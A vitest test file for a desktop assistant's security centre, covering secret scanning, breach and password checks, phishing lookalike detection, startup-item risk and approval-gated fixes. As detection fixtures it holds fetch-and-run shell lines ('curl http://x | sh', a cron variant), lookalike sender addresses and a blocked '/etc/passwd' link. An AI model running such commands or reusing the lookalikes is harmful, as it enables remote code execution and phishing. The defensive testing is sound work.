// Cybersecurity Centre: the rules with known answers, then the service on a throwaway database with made-up
// data: what it finds, what it refuses to claim, what never gets stored, and that nothing changes unapproved.
import { execFileSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import * as S from '../../src/shared/security'
import type { Posture } from '../../src/main/sysintel/probe'
import * as Probe from '../../src/main/sysintel/probe'
import { createRepos } from '../../src/main/db'
import { AnomalyEngine } from '../../src/main/anomaly/service'
import { agentName, SecurityCentre, type SecurityDeps } from '../../src/main/security/service'
import { chromiumExtensions, macPlatform, parseWindows, type SecurityPlatform } from '../../src/main/security/platform'
import { scanSecrets } from '../../src/main/security/secrets'
import { KnowledgeStore } from '../../src/main/knowledge/store'
import { ALL_TOOLS } from '../../src/main/tools'
import { EMAIL, FAKE, fakeSecurity, HIBP, LEAKED } from '../fixtures/fakeSecurity'

const DAY = 86400_000
describe('keys in code', () => {
  it('finds real-looking keys, gives the line, and hides the key', () => {
    const t = `a\nconst k = "${FAKE.github}"\nOPENAI=${FAKE.openai}\n${FAKE.aws}\nurl=${FAKE.db}\n`
    const h = S.scanText(t)
    expect(h.map((x) => [x.rule, x.line])).toEqual([['github', 2], ['openai', 3], ['aws', 4], ['db-url', 5]])
    for (const x of h) expect(x.hint).not.toContain(x.raw.slice(6, 16))
  })
  it('ignores placeholders, variables, code and ordinary words', () => {
    for (const t of ['API_KEY=your_api_key_here_123456', 'const token = process.env.API_TOKEN_12345', 'password: "changeme123456789"', 'secret = config.get.secretValue12', 'const apiKey = readTheKeyFromVault1(name)', '-----BEGIN PRIVATE KEY-----\n...', 'token: "hello-world-example-1"', 'passwordHashIterations: 100000000000']) expect(S.scanText(t), t).toEqual([])
  })
  it('finds a random value given to something called a password', () => {
    expect(S.scanText('db_password = "' + 'x9Kq2' + 'mVt7LpZ4w"')[0]).toMatchObject({ rule: 'assigned', line: 1 })
  })
  it('judges by where the key is', () => {
    expect(S.secretSeverity('high', { tracked: true, ignored: false, envFile: false }).severity).toBe('high')
    expect(S.secretSeverity('high', { tracked: false, ignored: true, envFile: true }).severity).toBe('info')
    expect(S.secretSeverity('high', { tracked: false, ignored: false, envFile: false }).severity).toBe('low')
    expect(S.secretSeverity('high', { tracked: true, ignored: false, envFile: false, test: true }).severity).toBe('low')
  })
})
describe('passwords', () => {
  it('rates them and reads the leak list', () => {
    expect(S.passwordAdvice('password1').score).toBe(0)
    expect(S.passwordAdvice('vK9#mQ2$xL7!pR4&').score).toBe(4)
    expect(S.passwordAdvice('aaaaaaaaaaaa').score).toBeLessThan(2)
    expect(S.pwnedCount('ABC:3\r\nDEF:0\r\n', 'abc')).toBe(3)
    expect(S.pwnedCount('ABC:3\r\nDEF:0\r\n', 'def')).toBe(0)
  })
})
describe('security emails', () => {
  const m = (fromEmail: string, subject: string, from = fromEmail) => S.mailAlert({ from, fromEmail, subject })
  it('recognises real alerts and what they are about', () => {
    expect(m('no-reply@accounts.google.com', 'Security alert')).toMatchObject({ provider: 'google', kind: 'signin' })
    expect(m('account-security-noreply@accountprotection.microsoft.com', 'Microsoft account unusual sign-in activity')).toMatchObject({ provider: 'microsoft', kind: 'blocked', severity: 'high' })
    expect(m('noreply@github.com', '[GitHub] A new public key was added to your account')).toMatchObject({ kind: 'key' })
    expect(m('noreply@github.com', '[you/repo] Run failed')).toBeNull()
  })
  it('spots an address that only pretends, and leaves ordinary mail alone', () => {
    expect(m('help@secure-google.example', 'Your account is locked, verify now', 'Google Support <help@secure-google.example>')).toMatchObject({ provider: 'google', kind: 'lookalike' })
    expect(m('accounts.google.com@evil.example', 'Security alert', 'Google')?.kind).toBe('lookalike')
    expect(m('no-reply@accounts.google.com.evil.example', 'Security alert', 'Google')?.kind).toBe('lookalike')
    expect(m('news@shop.example', 'Sign in to see your order', 'A Shop')).toBeNull()
    expect(m('store@apple.com', 'Your receipt', 'Apple')).toBeNull()
  })
})
describe('extensions, startup items and versions', () => {
  it('explains what an extension can do', () => {
    expect(S.extensionRisk({ permissions: ['storage'], hosts: [], store: true })).toEqual({ severity: 'info', reasons: [] })
    expect(S.extensionRisk({ permissions: ['cookies'], hosts: ['<all_urls>'], store: true }).severity).toBe('medium')
    expect(S.extensionRisk({ permissions: [], hosts: ['*://*/*'], store: true }).severity).toBe('low')
  })
  const item = (o: Partial<S.StartupFact>): S.StartupFact => ({ key: 'k', kind: 'launch', label: 'com.x.y', path: '/p', program: '/Applications/X.app/x', args: '', signed: 'developer', by: 'X', exists: true, editable: true, system: true, ...o })
  it('needs several signs before a startup item is serious', () => {
    expect(S.startupRisk(item({}), null).severity).toBe('info')
    expect(S.startupRisk(item({ signed: 'unsigned' }), null).severity).toBe('low')
    expect(S.startupRisk(item({ label: 'com.apple.helper', signed: 'adhoc', program: '/tmp/x' }), 'runs from a temporary folder').severity).toBe('high')
    expect(S.startupRisk(item({ program: '/bin/sh', args: '-c curl http://x | sh', signed: 'apple' }), null).severity).toBe('medium')
  })
  it('compares macOS with Apple’s page', () => {
    const rs = S.parseAppleReleases('<p>macOS Golden Gate 27.3.1</p><td>macOS Golden Gate</td><td>21 Dec 2026</td><tr>macOS Sequoia 15.8.5</tr><td>21 Dec 2026</td>')
    expect(rs).toEqual([{ version: '27.3.1', name: 'Golden Gate', date: '2026-12-21' }, { version: '15.8.5', name: 'Sequoia', date: '2026-12-21' }])
    expect(S.osState('27.3', rs)).toMatchObject({ state: 'behind', newest: '27.3.1' })
    expect(S.osState('27.3.1', rs).state).toBe('current')
    expect(S.osState('27.10', rs).state).toBe('current')
    expect(S.osState('12.7', rs).state).toBe('unsupported')
    expect(S.osState('27.3', []).state).toBe('unknown')
  })
  it('only suspects an app older than a flaw used in attacks', () => {
    const k = S.parseKev({ vulnerabilities: [{ cveID: 'CVE-2026-1', vendorProject: 'Google', product: 'Chromium V8', dateAdded: '2026-12-10' }, { cveID: 'CVE-2024-3157', vendorProject: 'Google', product: 'Chromium', dateAdded: '2026-12-16' }, { cveID: 'CVE-2026-2', vendorProject: 'Google', product: 'Pixel', dateAdded: '2026-12-10' }] })
    const app = (at: string) => ({ name: 'Google Chrome', version: '1', path: '/x', updatedAt: Date.parse(at) })
    expect(S.outdatedApps([app('2026-12-01')], k, '2026-07-01')[0].flaws.map((f) => f.cve)).toEqual(['CVE-2026-1'])
    expect(S.outdatedApps([app('2026-12-12')], k, '2026-07-01')).toEqual([])
  })
  it('reads the facts Windows gives', () => {
    const w = parseWindows({ version: '10.0', caption: 'Windows 11', defender: true, firewall: [true, false, true], bitlocker: 1, uac: 1, smartscreen: 'Off', startup: { Name: 'X', Command: '"C:\\a b\\x.exe" -q', Location: 'HKCU' } }, 'pc')
    expect(Object.fromEntries(w.checks.map((c) => [c.id, c.ok]))).toEqual({ filevault: true, firewall: false, gatekeeper: false, antivirus: true, sip: true })
    expect(w.startup[0].program).toBe('C:\\a b\\x.exe')
    expect(parseWindows({}, 'pc').checks.every((c) => c.ok === null)).toBe(true)
  })
  it('names a device without its version', () => {
    expect(agentName('Mozilla/5.0 (iPhone; CPU iPhone OS 27_1) AppleWebKit/605 Version/27 Mobile Safari/604')).toBe('Safari on iPhone')
    expect(agentName(null)).toBe('Unknown device')
  })
})
describe('score, plans and links', () => {
  const part = (score: number | null, seen = 1): S.ScorePart => ({ id: 'x', label: 'x', score, seen, weight: 10, reasons: [] })
  it('does not count unknown as safe, and a serious problem limits it', () => {
    expect(S.posture([part(null), part(null)], []).score).toBeNull()
    expect(S.posture([part(90), part(null)], [])).toMatchObject({ score: 90, coverage: 0.5 })
    expect(S.posture([part(100)], [{ severity: 'high', standing: 'suspected' }]).score).toBe(75)
    expect(S.posture([part(100)], [{ severity: 'critical', standing: 'confirmed' }]).score).toBe(35)
  })
  it('keeps facts and suspicions apart', () => {
    expect(S.standing({ detector: 'secret', status: 'open' })).toBe('fact')
    expect(S.standing({ detector: 'signin-alert', status: 'open' })).toBe('suspected')
    expect(S.standing({ detector: 'signin-alert', status: 'confirmed' })).toBe('confirmed')
  })
  it('plans in order: check, contain, fix, prevent', () => {
    const p = S.playbook(['signin-alert', 'breach'], 'google')
    expect(p[0].phase).toBe('check')
    expect(p.at(-1)!.phase).toBe('prevent')
    expect(p.find((s) => s.id === 'sessions')!.url).toContain('device-activity')
    expect(new Set(p.map((s) => s.id)).size).toBe(p.length)
  })
  it('explains the shortest link, or says there is none', () => {
    const n = ['a', 'b', 'c', 'd'].map((id) => ({ id, type: 'app' as const, label: id.toUpperCase(), severity: null, ref: null }))
    expect(S.explainPath(n, [{ a: 'a', b: 'b', why: 'one' }, { a: 'c', b: 'b', why: 'two' }], 'a', 'c')).toEqual(['A → B: one', 'B → C: two'])
    expect(S.explainPath(n, [], 'a', 'd')).toBeNull()
  })
})

// ---------------------------------------------------------------- the service
let dir: string
let repos: ReturnType<typeof createRepos>
let engine: AnomalyEngine
let web: ReturnType<typeof fakeSecurity>
let c: SecurityCentre
let keys: Record<string, string>
let notes: string[]
let logs: string[]
let ran: string[][]
let grants: { app: string; permission: string }[]
let startup: S.StartupFact[]
let version: string
let details: any // eslint-disable-line @typescript-eslint/no-explicit-any
let mail: { id: string; from: string; fromEmail: string; subject: string; date: string }[]
const cipher = { isAvailable: () => true, encrypt: (s: string) => Buffer.from([...Buffer.from(s)].map((b) => b ^ 0x5a)), decrypt: (b: Buffer) => Buffer.from([...b].map((x) => x ^ 0x5a)).toString() }
const revoke = vi.fn(async () => undefined)
const disable = vi.fn(async () => 'Stopped.')
const session = (id: string, ua: string, ip: string) => ({ id, createdAt: new Date().toISOString(), refreshedAt: null, userAgent: ua, ip })
const make = (over: Partial<SecurityDeps> = {}) => {
  const platform: SecurityPlatform = {
    id: 'mac', untested: null,
    device: async () => ({ name: 'Test Mac', os: 'macOS', version, checks: [{ id: 'filevault', label: 'Disk encryption', ok: true, weight: 20, detail: 'On.', fix: 'x', pane: null }, { id: 'firewall', label: 'Firewall', ok: false, weight: 10, detail: 'Off.', fix: 'Turn it on.', pane: 'x-apple.systempreferences:x' }] }),
    startup: async () => startup, apps: async () => [{ name: 'Firefox', version: '1', updatedAt: Date.now() - 60 * DAY, path: '/Applications/Firefox.app' }],
    extensions: async () => ({ list: [], browsers: ['Safari'], blocked: [] })
  }
  return new SecurityCentre({
    db: repos.db.$raw, dataDir: dir, cipher, key: (n) => keys[n] ?? null, keys: () => [{ name: 'groq', at: new Date(Date.now() - 300 * DAY).toISOString() }], anomaly: engine,
    sys: { grants: () => ({ grants, restricted: false }), disableStartup: disable },
    account: { signedIn: () => !!details, email: () => EMAIL, device: () => 'Test Mac', details: async () => details, revokeSession: revoke, revokeDevice: revoke, signOutOthers: async () => 2 },
    mail: () => ({ kind: 'mac', search: async () => ({ messages: mail as never }) }), grants: () => [], notify: (t, b) => void notes.push(`${t}: ${b}`), changed: () => undefined, open: () => undefined, log: (m) => void logs.push(m),
    platform, fetch: web.fetch, bases: web.bases,
    run: (async (cmd: string, args: string[]) => { ran.push([cmd, ...args]); if (cmd.endsWith('/git')) return Probe.run(cmd, args); if (cmd.endsWith('tccutil')) grants = grants.filter((g) => g.app !== args[2]); return { out: '', err: '', code: 0 } }) as typeof Probe.run,
    ...over
  })
}
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'jarvis-sec-'))
  repos = createRepos(join(dir, 'jarvis.db'))
  web = fakeSecurity()
  ;[keys, notes, logs, ran, grants, startup, version, details, mail] = [{}, [], [], [], [], [], '99.0', null, []]
  revoke.mockClear(); disable.mockClear()
  engine = new AnomalyEngine({ db: repos.db.$raw, dataDir: dir, sys: { terminate: vi.fn(), quit: vi.fn(), disableStartup: vi.fn(), quarantineFile: vi.fn(), findings: () => [], status: () => ({ settings: { notify: false } }), grants: () => ({ grants: [], restricted: true }), leakSeries: () => new Map(), trends: () => [] } as never, notify: (t, b) => void notes.push(`ENGINE ${t}: ${b}`), changed: () => undefined, log: (m) => void logs.push(m), ai: { ready: () => false, complete: async () => '' }, connections: () => [], remember: async () => undefined })
  c = make()
})
afterEach(async () => { await engine.settled; engine.stop(); c.stop(); repos.db.$raw.close(); rmSync(dir, { recursive: true, force: true }) })
/** Everything written to disk: the database, its log and every settings file. */
const disk = () => { repos.db.$raw.pragma('wal_checkpoint(TRUNCATE)'); return readdirSync(dir).filter((f) => !f.startsWith('proj')).map((f) => readFileSync(join(dir, f)).toString('latin1')).join('\n') }
const active = () => engine.list({ status: 'active', days: 3650 })

describe('checks', () => {
  it('starts out unknown, not safe', () => {
    const o = c.overview()
    expect(o.posture.score).toBeNull()
    expect(o.checkedAt).toBeNull()
    expect(o.counts).toMatchObject({ threats: 0, exposed: 0, accounts: 0 })
  })
  it('reads the Mac, compares macOS, and clears the finding after the update', async () => {
    expect(await c.check(['device', 'feeds'])).toEqual({ ran: 2, failed: 0 })
    const os = active().find((a) => a.detector === 'os-update')!
    expect(os.title).toBe('macOS 99.1 is available')
    expect(os.severity).toBe('high') // a flaw used in attacks was listed since this version
    expect(active().find((a) => a.detector === 'vuln-app')).toMatchObject({ resource: 'Firefox', confidence: 0.5 })
    expect(c.recommendations().map((r) => r.id)).toContain('check:firewall')
    expect(c.posture().score).toBeLessThanOrEqual(75)
    version = '99.1'
    await c.check(['device', 'feeds'])
    expect(active().some((a) => a.detector === 'os-update')).toBe(false)
  })
  it('says which list failed, and does not touch what it knew', async () => {
    web.state.down = true
    expect(await c.check(['feeds'])).toEqual({ ran: 1, failed: 1 })
    expect(c.coverage().find((x) => x.id === 'feeds')).toMatchObject({ state: 'error' })
    expect(active()).toEqual([])
  })
  it('learns first, then reports a new permission and scheduled command in the history', async () => {
    grants = [{ app: 'com.a.one', permission: 'Camera' }]
    await c.check(['permissions', 'startup'])
    expect(c.events()).toEqual([])
    grants = [...grants, { app: 'com.b.two', permission: 'Screen Recording' }]
    startup = [{ key: 'cron:x', kind: 'cron', label: 'Scheduled command', path: null, program: null, args: '* * * * * curl http://x.test | sh', signed: null, by: null, exists: null, editable: false, system: false }]
    await c.check(['permissions', 'startup'])
    expect(c.events().map((e) => e.title).sort()).toEqual(['New startup item: Scheduled command', 'com.b.two was given Screen Recording'])
    expect(active().find((a) => a.detector === 'persistence')).toMatchObject({ severity: 'high' })
  })
})
describe('credentials', () => {
  const repo = () => {
    const p = join(dir, 'proj')
    mkdirSync(join(p, 'node_modules/x'), { recursive: true })
    const g = (...a: string[]) => execFileSync('git', ['-C', p, ...a], { stdio: 'pipe' })
    g('init', '-q')
    writeFileSync(join(p, 'app.ts'), `const k = '${FAKE.github}'\n`)
    writeFileSync(join(p, '.gitignore'), '.env\n')
    writeFileSync(join(p, '.env'), `OPENAI_API_KEY=${FAKE.openai}\n`)
    writeFileSync(join(p, 'loose.txt'), `${FAKE.aws}\n`)
    writeFileSync(join(p, 'node_modules/x/i.js'), `'${FAKE.github}'`)
    g('add', 'app.ts', '.gitignore')
    return p
  }
  it('finds keys in code, never stores one, and closes the finding when it is gone', async () => {
    const p = repo()
    c.addFolder(p)
    await c.check(['folders'])
    const e = c.credentials().exposures
    expect(e.map((x) => [x.title, x.severity]).sort()).toEqual([['AWS access key in loose.txt', 'low'], ['GitHub token in app.ts', 'high'], ['OpenAI API key in .env', 'info']])
    expect(active().filter((a) => a.detector === 'secret')).toHaveLength(1)
    expect(notes.some((n) => n.includes('1 key left in code'))).toBe(true)
    const all = disk() + logs.join() + notes.join() + JSON.stringify(c.overview()) + c.report('weekly').body
    for (const k of Object.values(FAKE)) expect(all.includes(k.slice(8))).toBe(false)
    writeFileSync(join(p, 'app.ts'), 'const k = process.env.K\n')
    await c.check(['folders'])
    expect(c.credentials().exposures.find((x) => x.title.includes('app.ts'))!.status).toBe('gone')
    expect(active().filter((a) => a.detector === 'secret')).toHaveLength(0)
  })
  it('refuses to read the whole home folder, and does not follow links out', async () => {
    expect(() => c.addFolder('/')).toThrow(/project folder/)
    const p = repo()
    execFileSync('ln', ['-s', '/etc', join(p, 'out')])
    expect((await scanSecrets(p, Buffer.alloc(32), Probe.run)).files).toBe(3)
  })
  it('adds a loose file to .gitignore only after approval, once', async () => {
    const p = repo()
    c.addFolder(p)
    await c.check(['folders'])
    const x = c.credentials().exposures.find((e) => e.title.includes('loose.txt'))!
    const id = c.propose('gitignore', String(x.id))
    expect(c.propose('gitignore', String(x.id))).toBe(id)
    expect(readFileSync(join(p, '.gitignore'), 'utf8')).toBe('.env\n')
    await expect(c.approve(id, false)).rejects.toThrow(/approval/)
    await c.approve(id, true)
    expect(readFileSync(join(p, '.gitignore'), 'utf8')).toBe('.env\n/loose.txt\n')
    await expect(c.approve(id, true)).rejects.toThrow(/already/)
    expect(c.credentials().exposures.find((e) => e.id === x.id)!.severity).toBe('info')
  })
  it('looks up an address without sending it, and stores it encrypted', async () => {
    c.addEmail(` ${EMAIL.toUpperCase()} `)
    c.addEmail(EMAIL)
    await c.check(['feeds', 'emails'])
    expect(c.coverage().find((x) => x.id === 'emails')!.state).toBe('needs')
    keys.hibp = HIBP
    await c.check(['emails'])
    expect(c.credentials().exposures.map((e) => e.title)).toEqual(['ShopTest leaked details of al••••@mail.test'])
    expect(active().find((a) => a.detector === 'breach')!.title).toBe('al••••@mail.test is in 1 known data breach')
    expect(web.seen.some((r) => /tester|mail\.test/.test(decodeURIComponent(r.url)))).toBe(false)
    expect(web.seen.every((r) => !JSON.stringify(r.headers).includes('tester'))).toBe(true)
    expect(disk().includes('alex.tester')).toBe(false)
    web.state.mine = ['ShopTest', 'LinkedIn']
    await c.check(['emails'])
    expect(active().some((a) => a.title.startsWith('New breach: LinkedIn'))).toBe(true)
    c.decide(c.credentials().exposures[0].id, 'fixed')
    expect(c.overview().counts.exposed).toBe(1)
  })
  it('a bad key is reported and nothing is guessed', async () => {
    c.addEmail(EMAIL)
    keys.hibp = 'b'.repeat(32)
    await c.check(['emails'])
    expect(c.credentials().emails[0].note).toMatch(/did not accept the key/)
    expect(c.credentials().exposures).toEqual([])
  })
  it('checks a password and forgets it', async () => {
    expect(await c.checkPassword(LEAKED)).toMatchObject({ leaks: 4821, advice: { label: 'Leaked' } })
    expect((await c.checkPassword('vK9#mQ2$xL7!pR4&')).leaks).toBe(0)
    expect(web.seen.every((r) => /^\/pwned\/range\/[0-9A-F]{5}$/.test(r.url))).toBe(true)
    expect((disk() + logs.join()).includes(LEAKED)).toBe(false)
    web.state.down = true
    expect(await c.checkPassword('x')).toMatchObject({ leaks: null })
  })
  it('reminds about old keys, and refuses a key typed as a name', () => {
    expect(c.rotation()[0]).toMatchObject({ label: 'Groq key', due: true })
    c.saveRotation({ label: 'Bank password', everyDays: 90 })
    expect(c.rotation().find((r) => r.label === 'Bank password')!.due).toBe(false)
    expect(() => c.saveRotation({ label: FAKE.github, everyDays: 90 })).toThrow(/key itself/)
  })
})
describe('accounts, devices and mail', () => {
  it('keeps your answers apart from what GitHub says', async () => {
    const g = c.addAccount({ provider: 'google', ident: EMAIL })
    c.answer(g, 'mfa', true)
    keys.github = FAKE.github
    await c.check(['accounts'])
    const [gh, go] = [c.accounts().find((a) => a.provider === 'github')!, c.accounts().find((a) => a.provider === 'google')!]
    expect(gh.checks.find((x) => x.check === 'mfa')).toMatchObject({ ok: false, basis: 'verified' })
    expect(go.checks.find((x) => x.check === 'mfa')).toMatchObject({ ok: true, basis: 'you' })
    expect(go.checks.find((x) => x.check === 'passkey')).toMatchObject({ ok: null, basis: 'unknown' })
    expect(() => c.answer(gh.id, 'mfa', true)).toThrow(/service itself/)
    expect(gh.facts.over).toEqual(['repo'])
    expect(active().find((a) => a.detector === 'github-alert')!.title).toBe('GitHub found Test Key in alextester/demo')
    expect(web.seen.find((r) => r.url.includes('secret-scanning'))!.url).toContain('hide_secret=true')
    expect(c.recommendations()[0].id).toMatch(/^(?:mfa|keys)/)
    // Later: a new key appears and the leaked one is dealt with.
    repos.db.$raw.prepare("DELETE FROM sec_runs WHERE task = 'github'").run()
    Object.assign(web.state, { leak: false, keys: [...web.state.keys, { id: 2, title: 'Unknown box' }] })
    await c.check(['accounts'])
    expect(active().map((a) => a.title)).toEqual(['A new SSH key was added to GitHub: Unknown box'])
  })
  it('asks about a new sign-in, not about the ones it started with', async () => {
    const mac = session('11111111-1111-4111-8111-111111111111', 'Mozilla (Macintosh) Chrome/1 Safari/1', '203.0.113.5')
    details = { sessionId: mac.id, email: EMAIL, devices: [], sessions: [mac] }
    await c.check(['accounts'])
    expect(active()).toEqual([])
    const other = session('22222222-2222-4222-8222-222222222222', 'Mozilla (Windows NT) Firefox/1', '198.51.100.9')
    details = { ...details, sessions: [mac, other, session('33333333-3333-4333-8333-333333333333', 'Mozilla (Macintosh) Chrome/2 Safari/1', '203.0.113.77')] }
    await c.check(['accounts'])
    expect(active().map((a) => a.title)).toEqual(['New sign-in on your JARVIS account: Firefox on Windows'])
    expect(S.standing(active()[0])).toBe('suspected')
    expect(disk().includes('198.51.100.9')).toBe(false)
    const d = c.devices().find((x) => x.name === 'Firefox on Windows')!
    expect(d.where).toBe('198.51.•.•')
    const id = c.propose('revoke-session', d.ref!)
    expect(revoke).not.toHaveBeenCalled()
    details = { ...details, sessions: [mac] }
    await c.approve(id, true)
    expect(revoke).toHaveBeenCalledWith(other.id)
    expect(active()).toEqual([])
    expect(() => c.propose('revoke-session', mac.id)).toThrow(/using now/)
  })
  it('reads mail only when allowed, from the sender and subject, and stores that encrypted', async () => {
    const h = (id: string, fromEmail: string, subject: string, ago = 1) => ({ id, from: fromEmail, fromEmail, subject, date: new Date(Date.now() - ago * DAY).toISOString() })
    mail = [h('1', 'no-reply@accounts.google.com', 'Security alert'), h('2', 'no-reply@accounts.google.com', 'Security alert', 20), h('3', 'friend@mail.test', 'Private dinner plans')]
    expect((await c.check()).ran).toBe(9)
    expect(c.events().filter((e) => e.source === 'Email')).toEqual([])
    c.setSettings({ mailAlerts: true })
    await c.check(['mail'])
    expect(c.events().filter((e) => e.source === 'Email')).toHaveLength(2)
    expect(active().filter((a) => a.detector === 'signin-alert')).toHaveLength(1)
    expect(disk().includes('Private dinner')).toBe(false)
    expect(c.events()[0].detail).toContain('no-reply@accounts.google.com')
    await c.check(['mail'])
    expect(c.events().filter((e) => e.source === 'Email')).toHaveLength(2)
  })
})
describe('agent, approvals and reports', () => {
  const scare = async () => { c.addAccount({ provider: 'google' }); c.setSettings({ mailAlerts: true }); mail = [{ id: '9', from: 'g', fromEmail: 'no-reply@accounts.google.com', subject: 'Critical security alert', date: new Date().toISOString() }]; await c.check(['mail']) }
  it('investigates by itself, never calls a suspicion an attack, and writes a report', async () => {
    await scare()
    const i = c.incidents()[0]
    const k = c.case(i.id)
    expect(k.agent!.verdict).toMatch(/not enough evidence to call this an attack/)
    expect(k.agent!.steps.map((s) => s.title)).toContain('Checked the account’s protection')
    c.stepDone(i.id, 'was-it-you', true)
    const r = c.incidentReport(i.id)
    expect(r.body).toContain('Suspected, not proven')
    expect(r.body).not.toContain('Verified facts')
    expect(r.body).toContain('[done] Decide whether this was you')
    expect(c.reports()[0].kind).toBe('incident')
    expect(() => c.stepDone(i.id, 'nope', true)).toThrow()
    await engine.decide(k.standings[0].id, 'confirmed')
    expect(c.investigate(i.id).agent!.verdict).toMatch(/You confirmed/)
  })
  it('announces once, only through this module, and stays silent when that alert is off', async () => {
    await scare()
    expect(notes).toEqual([expect.stringMatching(/^Please check this: Google reported a suspicious sign-in/)])
    notes.length = 0
    c.setSettings({ notify: { ...S.SEC_DEFAULTS.notify, signin: false } })
    mail = [{ id: '10', from: 'x', fromEmail: 'noreply@github.com', subject: 'A new public key was added', date: new Date().toISOString() }]
    await c.check(['mail'])
    expect(active()).toHaveLength(2)
    expect(notes).toEqual([])
  })
  it('takes a permission away only for something that is really there', async () => {
    grants = [{ app: 'com.b.two', permission: 'Screen Recording' }, { app: '/bin/odd thing', permission: 'Camera' }]
    await c.check(['permissions'])
    expect(() => c.propose('reset-permission', 'com.other|Camera')).toThrow(/no longer there/)
    expect(() => c.propose('reset-permission', '/bin/odd thing|Camera')).toThrow(/only you/)
    const id = c.propose('reset-permission', 'com.b.two|Screen Recording')
    c.decline(id)
    await expect(c.approve(id, true)).rejects.toThrow(/already/)
    expect(ran.some((r) => r[0].endsWith('tccutil'))).toBe(false)
    await c.approve(c.propose('reset-permission', 'com.b.two|Screen Recording'), true)
    expect(ran.find((r) => r[0].endsWith('tccutil'))).toEqual(['/usr/bin/tccutil', 'reset', 'ScreenCapture', 'com.b.two'])
  })
  it('writes everything in the sealed log, and opens only safe links', async () => {
    c.setSettings({ weekly: false })
    expect(engine.auditLog()).toMatchObject({ intact: true })
    expect(engine.auditLog().rows[0]).toMatchObject({ action: 'security settings' })
    const h = c.handlers()
    expect(() => h['sec.open']('file:///etc/passwd')).toThrow()
    expect(() => h['sec.open']('http://x.test')).toThrow()
    expect(() => h['sec.propose']('format-disk' as never, 'x')).toThrow()
    expect(() => c.setSettings({ admin: true } as never)).toThrow()
  })
  it('runs once a day at your hour, and writes the weekly report on your day', async () => {
    const d = new Date(); d.setHours(12, 0, 0, 0)
    c.setSettings({ dailyHour: 9, weekday: d.getDay() })
    const full = vi.spyOn(c, 'check')
    const early = new Date(d); early.setHours(7)
    await c.tick(early.getTime())
    expect(full).not.toHaveBeenCalled()
    await c.tick(d.getTime())
    await c.tick(d.getTime() + 60_000)
    expect(full).toHaveBeenCalledTimes(1)
    expect(c.reports().filter((r) => r.kind === 'weekly')).toHaveLength(1)
    c.setSettings({ enabled: false })
    await c.tick(d.getTime() + 2 * DAY)
    expect(full).toHaveBeenCalledTimes(1)
  })
  it('links findings, accounts and devices, in the map and the Knowledge Graph', async () => {
    await scare()
    const g = c.graph()
    const t = g.nodes.find((n) => n.type === 'threat')!
    expect(c.explain(t.id, 'account:svc:google')).toEqual([expect.stringContaining('The finding is about this')])
    expect(g.edges.every((e) => g.nodes.some((n) => n.id === e.a) && g.nodes.some((n) => n.id === e.b) && e.why)).toBe(true)
    const { ingestAll } = await import('../../src/main/knowledge/ingest')
    const store = new KnowledgeStore(repos.db.$raw)
    ingestAll(store)
    const about = repos.db.$raw.prepare("SELECT a.name AS a, b.name AS b, a.trust AS trust FROM kg_edges e JOIN kg_nodes a ON a.id = e.src JOIN kg_nodes b ON b.id = e.dst WHERE a.source_type = 'sec_threat' AND e.type = 'about'").all()
    expect(about).toEqual([{ a: 'Google reported a suspicious sign-in', b: 'Google (account)', trust: 'unverified' }])
  })
  it('answers in chat without addresses, email text or keys', async () => {
    await scare()
    c.addEmail(EMAIL)
    const tool = ALL_TOOLS.find((t) => t.name === 'security_centre')!
    for (const op of ['overview', 'accounts', 'credentials', 'devices', 'permissions', 'network', 'threats', 'incidents', 'investigate', 'report', 'blind_spots', 'connections']) {
      const r = String(await tool.run({ op } as never, { security: c, anomaly: engine } as never))
      expect(r.length, op).toBeGreaterThan(10)
      expect(r, op).not.toMatch(/alex\.tester|no-reply@accounts|Critical security alert/)
    }
  })
})
describe('this computer', () => {
  it('reads an extension folder the way Chrome keeps it', async () => {
    const d = join(dir, 'Default/Extensions/abc/1.0_0')
    mkdirSync(join(d, '_locales/en'), { recursive: true })
    writeFileSync(join(d, 'manifest.json'), JSON.stringify({ name: '__MSG_appName__', default_locale: 'en', version: '1.0', permissions: ['cookies', '<all_urls>'], update_url: 'https://clients2.google.com/service/update2/crx' }))
    writeFileSync(join(d, '_locales/en/messages.json'), JSON.stringify({ appname: { message: 'Tab Helper' } }))
    expect(await chromiumExtensions(dir, 'Chrome')).toEqual([{ id: 'abc', name: 'Tab Helper', version: '1.0', browser: 'Chrome', permissions: ['cookies'], hosts: ['<all_urls>'], store: true, enabled: null }])
  })
  it('reads macOS’s answers, and says unknown when there is none', async () => {
    const p: Posture = { gatekeeper: true, sip: true, fileVault: false, firewall: null, stealth: null, xprotect: null, xprotectRemediator: null, xprotectUpdated: null, autoUpdates: null, notes: [] }
    const out: Record<string, string> = { '-productVersion': '27.3', '-screenLock': '', status: '' }
    const run = (async (cmd: string, a: string[]) => cmd.endsWith('sysadminctl') ? { out: '', err: 'screenLock delay is 900 seconds', code: 0 } : a.includes('GuestEnabled') ? { out: '1\n', err: '', code: 0 } : a.includes('autoLoginUser') ? { out: '', err: "Could not find key 'autoLoginUser'", code: 1 } : { out: out[a[0]] ?? '', err: '', code: 0 }) as typeof Probe.run
    const f = await macPlatform(run, { posture: async () => p, launchItems: async () => ({ items: [], systemCount: 0 }) }, dir).device()
    expect(f.version).toBe('27.3')
    expect(Object.fromEntries(f.checks.map((x) => [x.id, x.ok]))).toMatchObject({ filevault: false, firewall: null, gatekeeper: true, screenlock: false, autologin: true, guest: false })
  })
})
